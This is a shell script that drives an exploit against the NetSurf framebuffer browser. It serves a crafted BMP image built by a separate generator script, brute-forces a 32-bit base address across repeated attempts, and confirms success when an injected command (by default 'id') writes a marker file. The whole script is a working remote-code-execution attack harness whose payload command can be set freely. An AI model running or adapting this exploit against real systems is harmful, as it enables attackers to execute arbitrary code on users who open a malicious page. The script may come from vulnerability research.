#!/bin/sh
N=${1:-1024}
PORT=${PORT:-8080}
ROOT=${ROOT:-/tmp/site}
GEN=${GEN:-$(dirname "$0")/exp/gen-remote.py}
SERVE=${SERVE:-$(dirname "$0")/exp/serve.py}
MARK=${MARK:-/tmp/win.txt}
CMD=${CMD:-id > /tmp/win.txt}
mkdir -p "$ROOT"
rm -f "$MARK"
python3 "$SERVE" "$ROOT" "$PORT" >/dev/null 2>&1 &
PID=$!
trap 'kill $PID 2>/dev/null' EXIT
sleep 1
i=0
while [ $i -lt $N ]; do
  base=$(printf "%x" $((0x56555000 + (i % 256) * 0x1000)))
  python3 "$GEN" "$base" "$ROOT/p.bmp" "$CMD" >/dev/null 2>&1
  timeout 8 netsurf-fb -f ram "http://127.0.0.1:$PORT/go" >/dev/null 2>&1
  if [ -f "$MARK" ]; then
    echo "SUCCESS attempt=$i base=0x$base"
    cat "$MARK"
    exit 0
  fi
  i=$((i+1))
  if [ $((i % 256)) -eq 0 ]; then echo "attempt $i"; fi
done
echo "NO SUCCESS in $N"
exit 1
